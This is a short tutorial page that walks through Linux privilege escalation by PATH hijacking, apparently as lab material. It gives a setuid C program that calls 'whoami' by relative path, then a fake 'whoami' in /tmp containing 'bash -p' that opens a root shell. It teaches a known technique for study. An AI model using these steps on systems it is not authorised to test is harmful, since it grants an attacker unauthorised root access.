---
icon: route
---

# PATH Hijacking (test.c) - Linux Privilege Escalation

Create a file in the **/tmp/test.c** directory with the following content:

```c
#include <stdio.h>

int main(){
	setuid(0);
	printf("\n[+] Currently we are the next user: \n\n");
	system("/usr/bin/whoami");
	printf("\n[+] Currently we are the next user: \n\n");
	system("whoami");
	return 0;
}
```

Compile the script with **`gcc`** and create the test file with **`-o`** by giving it sudoers permissions:

```bash
gcc test -o test
```

<figure><img src="../../.gitbook/assets/Pasted image 20231122231237.png" alt="" width="563"><figcaption></figcaption></figure>

If you run the script and filter by "whoami", you will notice that it executes it first with the absolute path, then in **relative**. This is a serious error if we **amend the $PATH**:

<figure><img src="../../.gitbook/assets/Pasted image 20231122231714.png" alt="" width="563"><figcaption></figcaption></figure>

Change **$PATH** and priority is given to /tmp path:

<div data-full-width="true"><figure><img src="../../.gitbook/assets/Pasted image 20231122231954.png" alt="" width="563"><figcaption></figcaption></figure></div>

Next, **create the following file in the tmp** directory:

```bash
touch whoami
chmod +x whoami
```

**Insert** the following content in the file:

```bash
bash -p
```

Run the **script test** again and with the $PATH, get access to Bash as a **root user**:

<figure><img src="../../.gitbook/assets/Pasted image 20231122232625.png" alt="" width="563"><figcaption></figcaption></figure>
